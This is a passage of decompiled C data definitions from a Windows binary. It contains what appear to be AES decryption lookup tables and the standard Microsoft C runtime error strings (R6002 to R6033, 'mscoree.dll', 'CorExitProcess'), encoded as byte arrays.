  -525245321, -2068091986, 0x1cfe81a0, -1795618773, 0x58704868, 0x198f45fd, -2020286868, -1219331080, 0x23ab73d3, -495826174, 0x57e31f8f, 
  0x2a6655ab, 0x7b2eb28, 0x32fb5c2, -1702443653, -1512884472, -231724921, -1306280027, -1174273174, 0x5ced1682, 0x2b8acf1c, -1834518092, 
  -252508174, -1588696606, -848962828, -721025602, 0x1fd13462, -1966823682, -1657524653, -1599933611, 0x32058ae1, 0x75a4f6eb, 0x390b83ec, 
  -1438621457, 0x65e719f, 0x51bd6e10, -113368694, 0x3d96dd06, -1361232379, 0x464de6bd, -1248766835, 0x571c45d, 0x6f0406d4, -10465259, 
  0x241998fb, -1747534359, -863420349, 0x7767d99e, -1112479678, -2012771957, 0x38e7195b, -612775698, 0x47a17c0a, -377732593, -906460130, 0, 
  -2096529274, 0x48322bed, -1407315600, 0x4e6c5a72, -67301633, 0x560f8538, 0x1e3daed5, 0x27362d39, 0x640a0fd9, 0x21685ca6, -778347692, 
  0x3a24362e, -1324610969, 0xf9357e7, -759894378, -1642357871, 0x4f80c0c5, -1570644960, 0x695a774b, 0x161c121a, 0xae293ba, -440360918, 
  0x433c22e0, 0x1d121b17, 0xb0e090d, -1376613433, -1188186456, -938205527, -2057834215, 0x4caf7507, -1141990947, -39616672, -1611202266, 
  -1134791947, -985373125, 0x345bfb7e, 0x768b4329, -590666810, 0x68b6edfc, 0x63b8e4f1, -891866660, 0x10426385, 0x40139722, 0x2084c611, 
  0x7d854a24, -120407235, 0x11aef932, 0x6dc729a1, 0x4b1d9e2f, -203640272, -334657966, -797457949, 0x6c2bb316, -1716948807, -99511224, 
  0x2247e964, -995558260, 0x1aa0f03f, -665420500, -282971248, -947435186, -1042728751, -24327518, 0x3698d40b, -811141759, 0x28a57ade, 
  0x26dab78e, -1539330625, -466863459, 0xd507892, -1687527476, 0x62547e46, -1024029421, -393160520, 0x5e2e39f7, -175979601, -1096852096, 
  0x7c69d093, -1452288723, -1278270190, 0x3bc8ac99, -1492117379, 0x6ee89c63, 0x7bdb3bbb, 0x9cd2678, -194094824, 0x1ec9ab7, -1467789414, 
  0x65e6956e, 0x7eaaffe6, 0x821bccf, -420538904, -642062437, -833982666, -722821367, -701910916, -1355701070, 0x312a3f23, 0x30c6a594, 
  -1070226842, 0x37744ebc, -1493400886, -1327460144, 0x1533a7d8, 0x4af10498, -146674470, 0xe7fcd50, 0x2f1791f6, -1921626666, 0x4d43efb0, 
  0x54ccaa4d, -538667516, -476130891, 0x1b4c6a88, -1195299809, 0x7f466551, 0x49d5eea, 0x5d018c35, 0x73fa8774, 0x2efb0b41, 0x5ab3671d, 
  0x5292dbd2, 0x33e91056, 0x136dd647, -1936009375, 0x7a37a10c, -1906706412, -1981082820, -288446169, 0x35b761c9, -304014107, 0x3c7a47b1, 
  0x599cd2df, 0x3f55f273, 0x791814ce, -1082931401, -363595827, 0x5b5ffdaa, 0x14df3d6f, -2038938405, -2117423117, 0x3eb968c4, 0x2c382434, 
  0x5fc2a340, 0x72161dc3, 0xcbce225, -1960297399, 0x41ff0d95, 0x7139a801, -569897805, -1663519516, -1872472383, 0x617bcb84, 0x70d532b6, 
  0x74486c5c, 0x42d0b857},
  {-1487908364, 0x65537e41, -1530717673, 0x5e963a27, 0x6bcb3bab, 0x45f11f9d, 0x58abacfa, 0x3934be3, -95084496, 0x6df6ad76, 0x769188cc, 
  0x4c25f502, -671330331, -875051734, 0x44802635, -1550863006, 0x5a49deb1, 0x1b6725ba, 0xe9845ea, -1058972162, 0x7502c32f, -267222708, 
  -1750889146, -104436781, 0x5fe7038f, -1667951214, 0x7aebbf6d, 0x59da9552, -2094148418, 0x21d35874, 0x692949e0, -935031095, -1989511742, 
  0x7978f48e, 0x3e6b9958, 0x71dd27b9, 0x4fb6bee1, -1390940024, -1402549984, 0x3ab47dce, 0x4a1863df, 0x3182e51a, 0x33609751, 0x7f456253, 
  0x77e0b164, -1367032981, -1608712575, 0x2b94f908, 0x68587048, -48656571, 0x6c8794de, -122203525, -752637069, 0x2e2724b, -1890065633, 
  -1423284651, 0x2807b2eb, -1039978571, 0x7b9a86c5, 0x8a5d337, -2014171096, -1515052097, 0x6aba0203, -2107839210, 0x1c2b8acf, -1265457287, 
  -219090169, -492745111, -187865638, -1093335547, 0x621fd134, -24460122, 0x539d342e, 0x55a0a2f3, -516815478, -344611594, -331805821, 
  -274055072, -1626972559, 0x1051bd6e, -1963377119, 0x63d96dd, 0x5aedd3e, -1119466010, -1917480620, 0x5d0571c4, -730921978, 0x15ff6050, 
  -81520232, -375925059, 0x43cc8940, -1636341799, 0x42bdb0e8, -1954019447, 0x5b38e719, -287606328, 0xa47a17c, 0xfe97c42, 0x1ec9f884, 0, 
  -2038232704, -314035669, 0x70ac1e11, 0x724e6c5a, -262898, 0x38560f85, -719438418, 0x3927362d, -647755249, -1507760036, 0x54d19b5b, 
  0x2e3a2436, 0x67b10c0a, -418409641, -1764576018, -1851909221, -984645440, 0x20a261dc, 0x4b695a77, 0x1a161c12, -1173691757, 0x2ae5c0a0, 
  -532464606, 0x171d121b, 0xd0b0e09, -944901493, -1464259146, -1446505442, 0x198557f1, 0x74caf75, -574886247, 0x60fda37f, 0x269ff701, 
  -172204942, 0x3bc54466, 0x7e345bfb, 0x29768b43, -958608605, -60246291, -245122844, -590686415, -2062531997, 0x22401397, 0x112084c6, 
  0x247d854a, 0x3df8d2bb, 0x3211aef9, -1586641111, 0x2f4b1d9e, 0x30f3dcb2, 0x52ec0d86, -472877119, 0x166c2bb3, -1181111952, 0x48fa1194, 
  0x642247e9, -1933268740, 0x3f1aa0f0, 0x2cd8567d, -1863376333, 0x4ec78749, -775825096, -1560376118, 0xb3698d4, -2117097739, -567761542, 
  -1910056265, -1079754835, -1645990854, -1844621192, -862229921, 0x4662547e, 0x13c2f68d, -1192718120, -144822727, -1342864701, -2134991011, 
  -1820562992, 0x2da96fd5, 0x12b3cf25, -1724135252, 0x7da71018, 0x636ee89c, -1149510853, 0x7809cd26, 0x18f46e59, -1224610662, -1700232369, 
  0x6e65e695, -427906305, -821550660, -387518699, -1680229657, 0x36ce4a6f, 0x9d4ea9f, 0x7cd629b0, -1297141340, 0x23312a3f, -1808742747, 
  0x66c035a2, -1137216434, -895026046, -793714544, -669699161, -1739919100, -621329940, 0x500e7fcd, -164685935, -695372211, -1337113617, 
  0x4d54ccaa, 0x4dfe496, -1243373871, -2011476886, 0x1fb8c12c, 0x517f4665, -368796322, 0x355d018c, 0x7473fa87, 0x412efb0b, 0x1d5ab367, 
  -766340389, 0x5633e910, 0x47136dd6, 0x618c9ad7, 0xc7a37a1, 0x148e59f8, 0x3c89eb13, 0x27eecea9, -919226527, -437395172, -1321436601, 
  -547775278, 0x733f55f2, -830924780, 0x37bf73c7, -840281097, -1436852227, 0x6f14df3d, -611944380, -209597777, -1002522264, 0x342c3824, 
  0x405fc2a3, -1015933411, 0x250cbce2, 0x498b283c, -1790836979, 0x17139a8, -1277294580, -459482956, -1047501738, -2073986101, -1234119374, 
  0x5c74486c, 0x5742d0b8},
  {-190361519, 0x4165537e, 0x17a4c31a, 0x275e963a, -1418998981, -1656360673, -94852180, -486304949, 0x30fa5520, 0x766df6ad, -864644728, 
  0x24c25f5, -438830001, 0x2acbd7c5, 0x35448026, 0x62a38fb5, -1319482914, -1172609243, -368142267, -20913827, 0x2f7502c3, 0x4cf01281, 
  0x4697a38d, -738605461, -1889540349, -1835231979, 0x6d7aebbf, 0x5259da95, -1098699308, 0x7421d358, -529979063, -909622130, -1031181707, 
  -1904641804, 0x583e6b99, -1183720153, -514869570, -2001922064, 0x20ac66c9, -835013507, -548792221, 0x1a3182e5, 0x51336097, 0x537f4562, 
  0x6477e0b1, 0x6bae84bb, -2120213250, 0x82b94f9, 0x48685870, 0x45fd198f, -563312748, 0x7bf8b752, 0x73d323ab, 0x4b02e272, 0x1f8f57e3, 
  0x55ab2a66, -349698126, -1245576401, -981755258, 0x3708a5d3, 0x2887f230, -1079659997, 0x36aba02, 0x16825ced, -820237430, 0x79b492a7, 
  0x7f2f0f3, 0x69e2a14e, -621490843, 0x5bed506, 0x34621fd1, -1493267772, 0x2e539d34, -212492126, -1964953083, -152341084, -2081670901, 
  0x60efaa40, 0x719f065e, 0x6e1051bd, 0x218af93e, -586793578, 0x3e05aedd, -423803315, 0x548db591, -1000536719, 0x6d46f04, 0x5015ff60, 
  -1728371687, -1108764714, 0x4043cc89, -643926169, -398279248, -1987344377, 0x195b38e7, -923870343, 0x7c0a47a1, 0x420fe97c, -2078357000, 0, 
  -2138668279, 0x2bed4832, 0x1170ac1e, 0x5a724e6c, 0xefffbfd, -2059905521, -1361764803, 0x2d392736, 0xfd9640a, 0x5ca62168, 0x5b54d19b, 
  0x362e3a24, 0xa67b10c, 0x57e70f93, -292105548, -1684955621, -1060810880, -601841055, 0x774b695a, 0x121a161c, -1816524062, -1607801408, 
  0x22e0433c, 0x1b171d12, 0x90d0b0e, -1949848078, -1230456531, 0x1ea9c814, -249985705, 0x75074caf, -1713521682, 0x7f60fda3, 0x1269ff7, 
  0x72f5bc5c, 0x663bc544, -75615141, 0x4329768b, 0x23c6dccb, -302225226, -453942344, 0x31dccad7, 0x63851042, -1759363053, -971956092, 
  0x4a247d85, -1153566510, -114159186, 0x29a16dc7, -1641067747, -1305414692, -2041385971, -1042034569, -1290376149, 0x70b999a9, -1807156719, 
  -379313593, -57883480, -264299872, 0x7d2cd856, 0x3390ef22, 0x494ec787, 0x38d1c1d9, -895287668, -737462632, -176042074, 0x7ade28a5, 
  -1215420710, -1379949505, 0x3a9de42c, 0x78920d50, 0x5fcc9b6a, 0x7e466254, -1928084746, -658970480, 0x39f75e2e, -1011878526, 0x5d80be9f, 
  -795640727, -718427793, 0x2512b3cf, -1399243832, 0x187da710, -1671205144, 0x3bbb7bdb, 0x267809cd, 0x5918f46e, -1699282452, 0x4f9aa883, 
  -1787927066, -1671510, -1127282655, 0x15e8e6ef, -409216582, 0x6f36ce4a, -1626745622, -1333995991, -1531793615, 0x3f23312a, -1517014842, 
  -1570324427, 0x4ebc3774, -2100648196, -1865371424, -1479011021, 0x4984af1, -321194175, -850391425, -1846137065, 0x4dd68d76, -273658557, 
  -1437772596, -1778065436, -776608866, 0x6a881b4c, 0x2c1fb8c1, 0x65517f46, 0x5eea049d, -1942659839, -2022411270, 0xb412efb, 0x671d5ab3, 
  -606973294, 0x105633e9, -699985043, -681472870, -1593017801, -132870567, 0x133c89eb, -1457000754, 0x61c935b7, 0x1ce5ede1, 0x47b13c7a, 
  -757114468, -227328171, 0x14ce7918, -952647821, -137500077, -39167137, 0x3d6f14df, 0x44db8678, -1342996022, 0x68c43eb9, 0x24342c38, 
  -1556062270, 0x1dc37216, -500888388, 0x3c498b28, 0xd9541ff, -1476300487, 0xcb3de08, -1260086056, 0x56c19064, -880516741, 0x32b670d5, 
  0x6c5c7448, -1202240816},
  {82, 82, 82, 82, 9, 9, 9, 9, 106, 106, 106, 106, 213, 213, 213, 213, 48, 48, 48, 48, 54, 54, 54, 54, 165, 165, 165, 165, 56, 56, 56, 56, 191, 
  191, 191, 191, 64, 64, 64, 64, 163, 163, 163, 163, 158, 158, 158, 158, 129, 129, 129, 129, 243, 243, 243, 243, 215, 215, 215, 215, 251, 251, 
  251, 251, 124, 124, 124, 124, 227, 227, 227, 227, 57, 57, 57, 57, 130, 130, 130, 130, 155, 155, 155, 155, 47, 47, 47, 47, 255, 255, 255, 255, 
  135, 135, 135, 135, 52, 52, 52, 52, 142, 142, 142, 142, 67, 67, 67, 67, 68, 68, 68, 68, 196, 196, 196, 196, 222, 222, 222, 222, 233, 233, 
  233, 233, 203, 203, 203, 203, 84, 84, 84, 84, 123, 123, 123, 123, 148, 148, 148, 148, 50, 50, 50, 50, 166, 166, 166, 166, 194, 194, 194, 194, 
  35, 35, 35, 35, 61, 61, 61, 61, 238, 238, 238, 238, 76, 76, 76, 76, 149, 149, 149, 149, 11, 11, 11, 11, 66, 66, 66, 66, 250, 250, 250, 250, 
  195, 195, 195, 195, 78, 78, 78, 78, 8, 8, 8, 8, 46, 46, 46, 46, 161, 161, 161, 161, 102, 102, 102, 102, 40, 40, 40, 40, 217, 217, 217, 217, 
  36, 36, 36, 36, 178, 178, 178, 178, 118, 118, 118, 118, 91, 91, 91, 91, 162, 162, 162, 162, 73, 73, 73, 73, 109, 109, 109, 109, 139, 139, 
  139, 139, 209, 209, 209, 209, 37, 37, 37, 37, 114, 114, 114, 114, 248, 248, 248, 248, 246, 246, 246, 246, 100, 100, 100, 100, 134, 134, 134, 
  134, 104, 104, 104, 104, 152, 152, 152, 152, 22, 22, 22, 22, 212, 212, 212, 212, 164, 164, 164, 164, 92, 92, 92, 92, 204, 204, 204, 204, 93, 
  93, 93, 93, 101, 101, 101, 101, 182, 182, 182, 182, 146, 146, 146, 146, 108, 108, 108, 108, 112, 112, 112, 112, 72, 72, 72, 72, 80, 80, 80, 
  80, 253, 253, 253, 253, 237, 237, 237, 237, 185, 185, 185, 185, 218, 218, 218, 218, 94, 94, 94, 94, 21, 21, 21, 21, 70, 70, 70, 70, 87, 87, 
  87, 87, 167, 167, 167, 167, 141, 141, 141, 141, 157, 157, 157, 157, 132, 132, 132, 132, 144, 144, 144, 144, 216, 216, 216, 216, 171, 171, 
  171, 171, 0, 0, 0, 0, 140, 140, 140, 140, 188, 188, 188, 188, 211, 211, 211, 211, 10, 10, 10, 10, 247, 247, 247, 247, 228, 228, 228, 228, 88, 
  88, 88, 88, 5, 5, 5, 5, 184, 184, 184, 184, 179, 179, 179, 179, 69, 69, 69, 69, 6, 6, 6, 6, 208, 208, 208, 208, 44, 44, 44, 44, 30, 30, 30, 
  30, 143, 143, 143, 143, 202, 202, 202, 202, 63, 63, 63, 63, 15, 15, 15, 15, 2, 2, 2, 2, 193, 193, 193, 193, 175, 175, 175, 175, 189, 189, 
  189, 189, 3, 3, 3, 3, 1, 1, 1, 1, 19, 19, 19, 19, 138, 138, 138, 138, 107, 107, 107, 107, 58, 58, 58, 58, 145, 145, 145, 145, 17, 17, 17, 17, 
  65, 65, 65, 65, 79, 79, 79, 79, 103, 103, 103, 103, 220, 220, 220, 220, 234, 234, 234, 234, 151, 151, 151, 151, 242, 242, 242, 242, 207, 207, 
  207, 207, 206, 206, 206, 206, 240, 240, 240, 240, 180, 180, 180, 180, 230, 230, 230, 230, 115, 115, 115, 115, 150, 150, 150, 150, 172, 172, 
  172, 172, 116, 116, 116, 116, 34, 34, 34, 34, 231, 231, 231, 231, 173, 173, 173, 173, 53, 53, 53, 53, 133, 133, 133, 133, 226, 226, 226, 226, 
  249, 249, 249, 249, 55, 55, 55, 55, 232, 232, 232, 232, 28, 28, 28, 28, 117, 117, 117, 117, 223, 223, 223, 223, 110, 110, 110, 110, 71, 71, 
  71, 71, 241, 241, 241, 241, 26, 26, 26, 26, 113, 113, 113, 113, 29, 29, 29, 29, 41, 41, 41, 41, 197, 197, 197, 197, 137, 137, 137, 137, 111, 
  111, 111, 111, 183, 183, 183, 183, 98, 98, 98, 98, 14, 14, 14, 14, 170, 170, 170, 170, 24, 24, 24, 24, 190, 190, 190, 190, 27, 27, 27, 27, 
  252, 252, 252, 252, 86, 86, 86, 86, 62, 62, 62, 62, 75, 75, 75, 75, 198, 198, 198, 198, 210, 210, 210, 210, 121, 121, 121, 121, 32, 32, 32, 
  32, 154, 154, 154, 154, 219, 219, 219, 219, 192, 192, 192, 192, 254, 254, 254, 254, 120, 120, 120, 120, 205, 205, 205, 205, 90, 90, 90, 90, 
  244, 244, 244, 244, 31, 31, 31, 31, 221, 221, 221, 221, 168, 168, 168, 168, 51, 51, 51, 51, 136, 136, 136, 136, 7, 7, 7, 7, 199, 199, 199, 
  199, 49, 49, 49, 49, 177, 177, 177, 177, 18, 18, 18, 18, 16, 16, 16, 16, 89, 89, 89, 89, 39, 39, 39, 39, 128, 128, 128, 128, 236, 236, 236, 
  236, 95, 95, 95, 95, 96, 96, 96, 96, 81, 81, 81, 81, 127, 127, 127, 127, 169, 169, 169, 169, 25, 25, 25, 25, 181, 181, 181, 181, 74, 74, 74, 
  74, 13, 13, 13, 13, 45, 45, 45, 45, 229, 229, 229, 229, 122, 122, 122, 122, 159, 159, 159, 159, 147, 147, 147, 147, 201, 201, 201, 201, 156, 
  156, 156, 156, 239, 239, 239, 239, 160, 160, 160, 160, 224, 224, 224, 224, 59, 59, 59, 59, 77, 77, 77, 77, 174, 174, 174, 174, 42, 42, 42, 
  42, 245, 245, 245, 245, 176, 176, 176, 176, 200, 200, 200, 200, 235, 235, 235, 235, 187, 187, 187, 187, 60, 60, 60, 60, 131, 131, 131, 131, 
  83, 83, 83, 83, 153, 153, 153, 153, 97, 97, 97, 97, 23, 23, 23, 23, 43, 43, 43, 43, 4, 4, 4, 4, 126, 126, 126, 126, 186, 186, 186, 186, 119, 
  119, 119, 119, 214, 214, 214, 214, 38, 38, 38, 38, 225, 225, 225, 225, 105, 105, 105, 105, 20, 20, 20, 20, 99, 99, 99, 99, 85, 85, 85, 85, 
  33, 33, 33, 33, 12, 12, 12, 12, 125, 125, 125, 125},
  {0, 0, 0, 1},
  {0, 0, 0, 2, 0, 0, 0, 4, 0, 0, 0, 8, 0, 0, 0, 16, 0, 0, 0, 32, 0, 0, 0, 64, 0, 0, 0, 128},
  {0, 0, 0, 27, 0, 0, 0, 54},
};
struct data_442a1c data_442a1c = {
  {40, 0, 110, 0, 117, 0, 108, 0, 108, 0, 41, 0, 0, 0, 0, 0, 0, 0, 0, 0, 6, 0, 0, 6, 0, 1, 0, 0, 16, 0, 3, 6, 0, 6, 2, 16, 4, 69, 69, 69, 5, 5, 
  5, 5, 5, 53, 48, 0, 80, 0, 0, 0, 0, 40, 32, 56, 80, 88, 7, 8, 0, 55, 48, 48, 87, 80, 7, 0, 0, 32, 32, 8, 0, 0, 0, 0, 8, 96, 104, 96, 96, 96, 
  96, 0, 0, 120, 112, 120, 120, 120, 120, 8, 7, 8, 0, 0, 7, 0, 8, 8, 8, 0, 0, 8, 0, 8, 0, 7, 8},
  {(void *)&dword_45be90, (void *)&dword_45bee0},
  {109, 0, 115, 0, 99, 0, 111, 0, 114, 0, 101, 0, 101, 0, 46, 0, 100, 0, 108, 0, 108, 0, 0, 0, 67, 111, 114, 69, 120, 105, 116, 80, 114, 111, 
  99, 101, 115, 115},
  {2, (int)(void *)&byte_442b78, 8, (int)(void *)&byte_442bd8, 9, (int)(void *)&byte_442c30, 10, (int)(void *)&byte_442c88, 16, 
  (int)(void *)&byte_442cd0, 17, (int)(void *)&byte_442d28, 18, (int)(void *)&byte_442d88, 19, (int)(void *)&byte_442dd0, 24, 
  (int)(void *)&byte_442e28, 25, (int)(void *)&byte_442e98, 26, (int)(void *)&byte_442ee8, 27, (int)(void *)&byte_442f58, 28, 
  (int)(void *)&byte_442fc8, 30, (int)(void *)&byte_443014, 31, (int)(void *)&byte_443058, 32, (int)(void *)&byte_443120, 33, 
  (int)(void *)&byte_443188, 34, (int)(void *)&byte_443378, 120, (int)(void *)&byte_4433e0, 121, (int)(void *)&byte_443400, 122, 
  (int)(void *)&byte_44341c, 252, (int)(void *)&byte_443438, 255},
  {(void *)&byte_443440},
  {82, 0, 54, 0, 48, 0, 48, 0, 50, 0, 13, 0, 10, 0, 45, 0, 32, 0, 102, 0, 108, 0, 111, 0, 97, 0, 116, 0, 105, 0, 110, 0, 103, 0, 32, 0, 112, 0, 
  111, 0, 105, 0, 110, 0, 116, 0, 32, 0, 115, 0, 117, 0, 112, 0, 112, 0, 111, 0, 114, 0, 116, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 108, 0, 
  111, 0, 97, 0, 100, 0, 101, 0, 100, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 48, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 97, 0, 114, 0, 103, 0, 117, 0, 109, 0, 101, 0, 110, 0, 
  116, 0, 115, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 48, 0, 57, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 101, 0, 110, 0, 118, 0, 105, 0, 114, 0, 111, 0, 110, 0, 
  109, 0, 101, 0, 110, 0, 116, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 48, 0, 13, 0, 10, 0, 45, 0, 32, 0, 97, 0, 98, 0, 111, 0, 114, 0, 116, 0, 40, 0, 41, 0, 32, 0, 104, 0, 97, 0, 115, 
  0, 32, 0, 98, 0, 101, 0, 101, 0, 110, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 101, 0, 100, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 54, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 116, 0, 104, 0, 114, 0, 101, 0, 97, 0, 100, 0, 32, 0, 100, 
  0, 97, 0, 116, 0, 97, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 55, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 101, 0, 120, 0, 112, 0, 101, 0, 99, 0, 116, 0, 101, 0, 100, 0, 
  32, 0, 109, 0, 117, 0, 108, 0, 116, 0, 105, 0, 116, 0, 104, 0, 114, 0, 101, 0, 97, 0, 100, 0, 32, 0, 108, 0, 111, 0, 99, 0, 107, 0, 32, 0, 
  101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 101, 0, 120, 0, 112, 0, 101, 0, 99, 0, 116, 0, 101, 0, 100, 0, 
  32, 0, 104, 0, 101, 0, 97, 0, 112, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 57, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 97, 0, 98, 0, 108, 0, 101, 0, 32, 0, 116, 0, 111, 0, 32, 0, 
  111, 0, 112, 0, 101, 0, 110, 0, 32, 0, 99, 0, 111, 0, 110, 0, 115, 0, 111, 0, 108, 0, 101, 0, 32, 0, 100, 0, 101, 0, 118, 0, 105, 0, 99, 0, 
  101, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 52, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 95, 0, 111, 0, 110, 0, 101, 0, 120, 0, 105, 0, 116, 0, 47, 
  0, 97, 0, 116, 0, 101, 0, 120, 0, 105, 0, 116, 0, 32, 0, 116, 0, 97, 0, 98, 0, 108, 0, 101, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 53, 0, 13, 0, 10, 0, 45, 0, 32, 0, 112, 0, 117, 0, 114, 0, 101, 0, 32, 0, 118, 0, 105, 0, 114, 0, 116, 0, 117, 0, 
  97, 0, 108, 0, 32, 0, 102, 0, 117, 0, 110, 0, 99, 0, 116, 0, 105, 0, 111, 0, 110, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 54, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 115, 0, 116, 0, 100, 0, 105, 0, 111, 0, 32, 0, 105, 0, 
  110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 55, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 108, 0, 111, 0, 119, 0, 105, 0, 111, 0, 32, 0, 105, 0, 
  110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 97, 0, 98, 0, 108, 0, 101, 0, 32, 0, 116, 0, 111, 0, 32, 0, 
  105, 0, 110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 32, 0, 104, 0, 101, 0, 97, 0, 112, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 48, 0, 13, 0, 10, 0, 45, 0, 32, 0, 67, 0, 82, 0, 84, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 105, 0, 110, 0, 
  105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 100, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 49, 0, 13, 0, 10, 0, 45, 0, 32, 0, 65, 0, 116, 0, 116, 0, 101, 0, 109, 0, 112, 0, 116, 0, 32, 0, 116, 0, 111, 0, 
  32, 0, 105, 0, 110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 32, 0, 116, 0, 104, 0, 101, 0, 32, 0, 67, 0, 82, 0, 84, 
  0, 32, 0, 109, 0, 111, 0, 114, 0, 101, 0, 32, 0, 116, 0, 104, 0, 97, 0, 110, 0, 32, 0, 111, 0, 110, 0, 99, 0, 101, 0, 46, 0, 10, 0, 84, 0, 
  104, 0, 105, 0, 115, 0, 32, 0, 105, 0, 110, 0, 100, 0, 105, 0, 99, 0, 97, 0, 116, 0, 101, 0, 115, 0, 32, 0, 97, 0, 32, 0, 98, 0, 117, 0, 103, 
  0, 32, 0, 105, 0, 110, 0, 32, 0, 121, 0, 111, 0, 117, 0, 114, 0, 32, 0, 97, 0, 112, 0, 112, 0, 108, 0, 105, 0, 99, 0, 97, 0, 116, 0, 105, 0, 
  111, 0, 110, 0, 46, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 50, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 108, 0, 111, 0, 99, 0, 97, 0, 108, 0, 101, 0, 32, 0, 105, 
  0, 110, 0, 102, 0, 111, 0, 114, 0, 109, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 51, 0, 13, 0, 10, 0, 45, 0, 32, 0, 65, 0, 116, 0, 116, 0, 101, 0, 109, 0, 112, 0, 116, 0, 32, 0, 116, 0, 111, 0, 
  32, 0, 117, 0, 115, 0, 101, 0, 32, 0, 77, 0, 83, 0, 73, 0, 76, 0, 32, 0, 99, 0, 111, 0, 100, 0, 101, 0, 32, 0, 102, 0, 114, 0, 111, 0, 109, 
  0, 32, 0, 116, 0, 104, 0, 105, 0, 115, 0, 32, 0, 97, 0, 115, 0, 115, 0, 101, 0, 109, 0, 98, 0, 108, 0, 121, 0, 32, 0, 100, 0, 117, 0, 114, 0, 
  105, 0, 110, 0, 103, 0, 32, 0, 110, 0, 97, 0, 116, 0, 105, 0, 118, 0, 101, 0, 32, 0, 99, 0, 111, 0, 100, 0, 101, 0, 32, 0, 105, 0, 110, 0, 
  105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 10, 0, 84, 0, 104, 0, 105, 0, 115, 0, 32, 0, 
  105, 0, 110, 0, 100, 0, 105, 0, 99, 0, 97, 0, 116, 0, 101, 0, 115, 0, 32, 0, 97, 0, 32, 0, 98, 0, 117, 0, 103, 0, 32, 0, 105, 0, 110, 0, 32, 
  0, 121, 0, 111, 0, 117, 0, 114, 0, 32, 0, 97, 0, 112, 0, 112, 0, 108, 0, 105, 0, 99, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 46, 0, 32, 0, 
